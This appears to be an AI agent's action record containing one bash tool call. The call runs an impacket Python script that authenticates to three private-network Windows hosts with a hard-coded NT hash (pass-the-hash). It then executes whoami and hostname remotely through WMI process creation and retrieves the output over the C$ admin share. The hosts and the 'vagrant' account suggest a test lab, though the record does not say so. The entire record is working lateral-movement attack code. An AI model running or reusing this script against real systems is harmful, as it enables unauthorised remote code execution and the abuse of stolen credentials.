# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"cd /tmp \u0026\u0026 timeout 240 python3 - \u003c\u003c'PY'\nimport time, traceback\nfrom binascii import unhexlify\nfrom impacket.smbconnection import SMBConnection\nfrom impacket.dcerpc.v5.dcomrt import DCOMConnection\nfrom impacket.dcerpc.v5.dcom import wmi\nfrom impacket.dcerpc.v5.dtypes import NULL\nNT=\"e02bc503339d51f71d913c245d35b50b\"\nfor ip,tag in [(\"192.168.56.10\",\"w10\"),(\"192.168.56.12\",\"w12\"),(\"192.168.56.23\",\"w23\")]:\n    try:\n        dcom=DCOMConnection(ip, username='vagrant', password='', domain='', lmhash='', nthash=NT, oxidResolver=True, doKerberos=False)\n        i=dcom.CoCreateInstanceEx(wmi.CLSID_WbemLevel1Login, wmi.IID_IWbemLevel1Login)\n        l=wmi.IWbemLevel1Login(i); s=l.NTLMLogin('//./root/cimv2', NULL, NULL)\n        wp,_=s.GetObject('Win32_Process')\n        cmd='cmd.exe /Q /c whoami \u003e C:\\\\Windows\\\\Temp\\\\%s.txt 2\u003e\u00261 \u0026 hostname \u003e\u003e C:\\\\Windows\\\\Temp\\\\%s.txt' % (tag,tag)\n        r=wp.Create(cmd, 'C:\\\\Windows\\\\System32\\\\', None)\n        print(\"%s create rc=%s\" % (ip, r.ReturnValue), flush=True)\n        time.sleep(4)\n        dcom.disconnect()\n        c=SMBConnection(ip,ip,sess_port=445,timeout=15); c.login(\"vagrant\",\"\",\"\",\"\",unhexlify(NT))\n        data=b\"\"\n        def cb(d):\n            global data\n            data+=d\n        try:\n            c.getFile(\"C$\",\"Windows\\\\Temp\\\\%s.txt\"%tag, cb)\n            print(\"=== %s ===\" % ip, data.decode(\"utf-8\",\"replace\"), flush=True)\n        except Exception as e:\n            print(\"  read err\", repr(e)[:100], flush=True)\n    except Exception as e:\n        print(\"%s ERR %s %s\" % (ip, type(e).__name__, str(e)[:100]), flush=True)\nPY","timeout":300},"identifier":"wmi_local_vagrant_test"}
```

